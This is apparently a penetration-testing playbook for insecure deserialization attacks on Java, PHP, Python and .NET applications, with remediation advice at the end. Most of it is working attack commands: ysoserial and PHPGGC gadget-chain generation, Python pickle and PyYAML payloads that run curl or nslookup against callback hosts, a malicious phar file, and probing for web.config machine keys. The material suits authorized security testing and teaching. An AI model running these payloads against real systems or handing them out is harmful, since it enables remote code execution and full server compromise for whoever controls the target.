# Insecure Deserialization Attacks

## Overview
Insecure deserialization occurs when an application deserializes untrusted data without proper validation, allowing attackers to manipulate serialized objects to achieve remote code execution, authentication bypass, or privilege escalation. This vulnerability class affects multiple languages and frameworks including Java (ObjectInputStream), PHP (unserialize), Python (pickle/yaml), and .NET (BinaryFormatter). This playbook covers identification of serialized data in transit, framework fingerprinting, payload generation, and exploitation.

## Prerequisites

```bash
# Tools and setup needed
java -version
python3 --version
php --version
curl --version
# ysoserial — Java deserialization payload generator
# Download: https://github.com/frohoff/ysoserial
wget -q https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar -O /opt/ysoserial.jar
# PHPGGC — PHP gadget chain generator
git clone https://github.com/ambionics/phpggc.git /opt/phpggc 2>/dev/null
pip install pyyaml requests
```

---

## Phase 1: Identify Serialized Data in Requests

```bash
# Intercept and examine HTTP traffic for serialized object signatures

# Java serialized objects start with magic bytes: AC ED 00 05 (hex) or rO0AB (base64)
# Search for base64-encoded Java objects in cookies and parameters
curl -s -v "https://TARGET/" 2>&1 | grep -i "set-cookie\|cookie" | \
  tee /workspace/output/TARGET_deser_cookies.txt

# Decode cookies and check for serialization markers
curl -s -v "https://TARGET/" 2>&1 | grep -oP 'Set-Cookie: \K[^;]+' | while read cookie; do
  NAME=$(echo "$cookie" | cut -d= -f1)
  VALUE=$(echo "$cookie" | cut -d= -f2-)
  echo "--- Cookie: $NAME ---"
  # Check for Java serialization (base64 rO0AB prefix)
  if echo "$VALUE" | base64 -d 2>/dev/null | xxd | head -1 | grep -q "aced 0005"; then
    echo "JAVA SERIALIZED OBJECT DETECTED in cookie: $NAME"
  fi
  # Check for PHP serialization (O:, a:, s: patterns)
  DECODED=$(echo "$VALUE" | base64 -d 2>/dev/null || echo "$VALUE" | python3 -c "import urllib.parse,sys; print(urllib.parse.unquote(sys.stdin.read()))" 2>/dev/null)
  if echo "$DECODED" | grep -qP '^(O:|a:|s:|i:|b:)'; then
    echo "PHP SERIALIZED OBJECT DETECTED in cookie: $NAME"
  fi
  # Check for Python pickle (gASV or \x80 prefix)
  if echo "$VALUE" | base64 -d 2>/dev/null | xxd | head -1 | grep -q "8004 95\|8003"; then
    echo "PYTHON PICKLE DETECTED in cookie: $NAME"
  fi
  # Check for .NET ViewState
  if echo "$NAME" | grep -qi "viewstate"; then
    echo ".NET VIEWSTATE DETECTED: $NAME"
  fi
done | tee /workspace/output/TARGET_deser_detection.txt

# Check POST bodies and hidden form fields
curl -s "https://TARGET/login" | grep -oE 'name="[^"]*"[^>]*value="[^"]*"' | \
  grep -iE "viewstate|token|session|object|data|state" | \
  tee -a /workspace/output/TARGET_deser_detection.txt

# Scan common endpoints that may accept serialized data
for endpoint in /api/session /api/import /api/export /xmlrpc /soap /rmi; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET$endpoint")
  echo "$endpoint -> $STATUS" | tee -a /workspace/output/TARGET_deser_endpoints.txt
done
```

---

## Phase 2: Java Deserialization — Detection & Exploitation

```bash
# Detect Java deserialization endpoints by sending invalid serialized data
# and checking for Java stack traces in error responses

# Generate a canary payload to detect deserialization
CANARY=$(echo -n "rO0ABXQABHRlc3Q=" | base64 -d | base64)

# Test common Java serialization entry points
for endpoint in / /login /api/session /invoker/JMXInvokerServlet /jmx-console /web-console; do
  RESP=$(curl -s -X POST "https://TARGET$endpoint" \
    -H "Content-Type: application/x-java-serialized-object" \
    --data-binary @<(echo -n "rO0ABXQABHRlc3Q=" | base64 -d) 2>/dev/null)
  if echo "$RESP" | grep -qi "java\.\|ClassNotFoundException\|InvalidClassException\|deseriali"; then
    echo "JAVA DESER ENDPOINT: $endpoint" | tee -a /workspace/output/TARGET_java_deser.txt
  fi
done

# Generate payloads with ysoserial for common gadget chains
# CommonsCollections1 — Apache Commons Collections 3.1
java -jar /opt/ysoserial.jar CommonsCollections1 'curl http://COLLABORATOR.burpcollaborator.net/java-rce' > /tmp/cc1_payload.bin

# CommonsCollections5 — works on more recent versions
java -jar /opt/ysoserial.jar CommonsCollections5 'curl http://COLLABORATOR.burpcollaborator.net/cc5' > /tmp/cc5_payload.bin

# CommonsBeanutils1
java -jar /opt/ysoserial.jar CommonsBeanutils1 'ping -c 3 COLLABORATOR.burpcollaborator.net' > /tmp/cb1_payload.bin

# Send payload to vulnerable endpoint
curl -s -X POST "https://TARGET/vulnerable-endpoint" \
  -H "Content-Type: application/x-java-serialized-object" \
  --data-binary @/tmp/cc1_payload.bin | tee /workspace/output/TARGET_java_exploit_resp.txt

# Base64-encode payload for cookie injection
cat /tmp/cc1_payload.bin | base64 -w0 > /tmp/cc1_b64.txt
curl -s "https://TARGET/" \
  -H "Cookie: session=$(cat /tmp/cc1_b64.txt)" | tee -a /workspace/output/TARGET_java_exploit_resp.txt

# DNS-based out-of-band detection (blind deserialization)
java -jar /opt/ysoserial.jar URLDNS 'http://java-deser.COLLABORATOR.burpcollaborator.net' > /tmp/urldns_payload.bin
curl -s -X POST "https://TARGET/api/import" \
  -H "Content-Type: application/x-java-serialized-object" \
  --data-binary @/tmp/urldns_payload.bin
echo "[*] Check Burp Collaborator / interactsh for DNS callback"
```

---

## Phase 3: PHP Deserialization — Detection & Exploitation

```bash
# PHP serialization format: O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}

# Detect PHP unserialize by injecting malformed serialized strings
curl -s "https://TARGET/profile" \
  -H "Cookie: user_data=O:1:\"X\":0:{}" 2>/dev/null | \
  grep -i "unserialize\|__wakeup\|__destruct\|Fatal error" | \
  tee /workspace/output/TARGET_php_deser.txt

# Test parameter-based deserialization
curl -s "https://TARGET/api/import?data=O:1:%22X%22:0:%7B%7D" | \
  grep -i "error\|unserialize\|class" | tee -a /workspace/output/TARGET_php_deser.txt

# Use PHPGGC to generate framework-specific gadget chains
# Laravel RCE
/opt/phpggc/phpggc Laravel/RCE1 system 'id' | base64 -w0 > /tmp/laravel_rce.txt
curl -s "https://TARGET/" \
  -H "Cookie: payload=$(cat /tmp/laravel_rce.txt)" | tee -a /workspace/output/TARGET_php_exploit.txt

# Symfony RCE
/opt/phpggc/phpggc Symfony/RCE4 exec 'curl http://COLLABORATOR.burpcollaborator.net/php-rce' | base64 -w0 > /tmp/symfony_rce.txt

# Magento
/opt/phpggc/phpggc Magento/SQLI 'SELECT sleep(5)' > /tmp/magento_sqli.bin

# WordPress (PHPMailer/Guzzle chains)
/opt/phpggc/phpggc Guzzle/RCE1 system 'id' | base64 -w0 > /tmp/guzzle_rce.txt

# Phar deserialization — upload a phar file that triggers deserialization
# when accessed via phar:// stream wrapper
php -r '
$phar = new Phar("/tmp/exploit.phar");
$phar->startBuffering();
$phar->setStub("<?php __HALT_COMPILER(); ?>");
$obj = new stdClass();
$obj->cmd = "id";
$phar->setMetadata($obj);
$phar->addFromString("test.txt", "test");
$phar->stopBuffering();
'
# Trigger via file operations: include(), fopen(), file_get_contents() with phar://
curl -s "https://TARGET/image?file=phar:///uploads/exploit.jpg" | \
  tee /workspace/output/TARGET_phar_exploit.txt
```

---

## Phase 4: Python Pickle Deserialization

```bash
# Python pickle can execute arbitrary code during deserialization

# Generate a pickle RCE payload
python3 -c "
import pickle, base64, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://COLLABORATOR.burpcollaborator.net/pickle-rce',))

payload = pickle.dumps(Exploit())
print(base64.b64encode(payload).decode())
" > /tmp/pickle_payload_b64.txt

# Send pickle payload via cookie or parameter
curl -s "https://TARGET/api/load-session" \
  -H "Cookie: session=$(cat /tmp/pickle_payload_b64.txt)" | \
  tee /workspace/output/TARGET_pickle_exploit.txt

# YAML deserialization (PyYAML unsafe_load)
# Payload triggers subprocess execution
cat > /tmp/yaml_exploit.yaml << 'YAMLEOF'
!!python/object/apply:subprocess.check_output
- ['curl', 'http://COLLABORATOR.burpcollaborator.net/yaml-rce']
YAMLEOF

curl -s -X POST "https://TARGET/api/config" \
  -H "Content-Type: application/x-yaml" \
  -d @/tmp/yaml_exploit.yaml | tee /workspace/output/TARGET_yaml_exploit.txt

# Alternative YAML payload using os.system
cat > /tmp/yaml_exploit2.yaml << 'YAMLEOF'
!!python/object/apply:os.system
- 'curl http://COLLABORATOR.burpcollaborator.net/yaml2'
YAMLEOF

curl -s -X POST "https://TARGET/api/import" \
  -H "Content-Type: text/yaml" \
  -d @/tmp/yaml_exploit2.yaml | tee -a /workspace/output/TARGET_yaml_exploit.txt
```

---

## Phase 5: .NET Deserialization

```bash
# .NET BinaryFormatter / ObjectStateFormatter / ViewState attacks

# Check for .NET ViewState without MAC validation
curl -s "https://TARGET/" | grep -oP '__VIEWSTATE[^"]*"[^"]*"' | \
  tee /workspace/output/TARGET_viewstate.txt

# Decode ViewState to check for encryption/signing
VIEWSTATE=$(curl -s "https://TARGET/" | grep -oP 'value="\K[^"]+' | head -1)
echo "$VIEWSTATE" | base64 -d | xxd | head -20 | tee /workspace/output/TARGET_viewstate_decoded.txt

# Use ysoserial.net concepts for payload generation
# TypeConfuseDelegate — works with BinaryFormatter
# PSObject — PowerShell-based execution
# ActivitySurrogateSelector — .NET remoting

# If ViewState MAC is disabled (enableViewStateMac="false"):
# The ViewState can be tampered with a malicious serialized object
# Use ysoserial.net to generate ViewState payloads

# Check web.config disclosure for ViewState keys
for path in /web.config /Web.config /WEB.CONFIG; do
  curl -s "https://TARGET$path" | grep -i "machineKey\|validationKey\|decryptionKey" | \
    tee -a /workspace/output/TARGET_machinekey.txt
done

# Test for .NET remoting endpoints
for endpoint in /remoting /remote /rpc /_remoting; do
  curl -s -X POST "https://TARGET$endpoint" \
    -H "Content-Type: application/octet-stream" \
    --data-binary @/tmp/cc1_payload.bin 2>/dev/null | head -5
done | tee /workspace/output/TARGET_dotnet_remoting.txt
```

---

## Phase 6: Blind Detection via DNS/HTTP Callbacks

```bash
# When no direct output is visible, use out-of-band detection

# Start interactsh listener (or use Burp Collaborator)
interactsh-client -v 2>&1 | tee /workspace/output/TARGET_interactsh.txt &
INTERACTSH_PID=$!
sleep 3

# Java URLDNS chain (triggers DNS lookup, no gadget dependencies)
java -jar /opt/ysoserial.jar URLDNS "http://java-test.INTERACTSH_DOMAIN" > /tmp/urldns.bin
curl -s -X POST "https://TARGET/api/import" \
  --data-binary @/tmp/urldns.bin -H "Content-Type: application/octet-stream"

# PHP DNS exfiltration
/opt/phpggc/phpggc -u Guzzle/RCE1 system "nslookup php-test.INTERACTSH_DOMAIN" | \
  curl -s "https://TARGET/" -H "Cookie: data=$(cat -)" > /dev/null

# Python OOB
python3 -c "
import pickle, base64
class P:
    def __reduce__(self):
        import os
        return (os.system, ('nslookup python-test.INTERACTSH_DOMAIN',))
print(base64.b64encode(pickle.dumps(P())).decode())
" | curl -s "https://TARGET/api/session" -H "Cookie: s=$(cat -)" > /dev/null

# Wait for callbacks
sleep 15
echo "[*] Check interactsh output for DNS/HTTP callbacks indicating successful deserialization"
kill $INTERACTSH_PID 2>/dev/null
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: Insecure Deserialization
Severity: Critical
Framework: <Java / PHP / Python / .NET>
Entry Point: <cookie name / parameter / endpoint>
Gadget Chain: <CommonsCollections1 / Laravel/RCE1 / pickle / etc.>
Evidence:
  - /workspace/output/TARGET_deser_detection.txt (serialization marker identification)
  - /workspace/output/TARGET_java_deser.txt (Java endpoint detection)
  - /workspace/output/TARGET_interactsh.txt (out-of-band callback confirmation)
Impact:
  - Remote Code Execution on application server
  - Full server compromise possible
Remediation:
  - Never deserialize untrusted input
  - Use safe serialization formats (JSON) instead of native serialization
  - Implement integrity checks (HMAC) on serialized data
  - Use allowlist-based deserialization filters (Java ObjectInputFilter)
  - Keep frameworks and libraries updated to patch known gadget chains
```
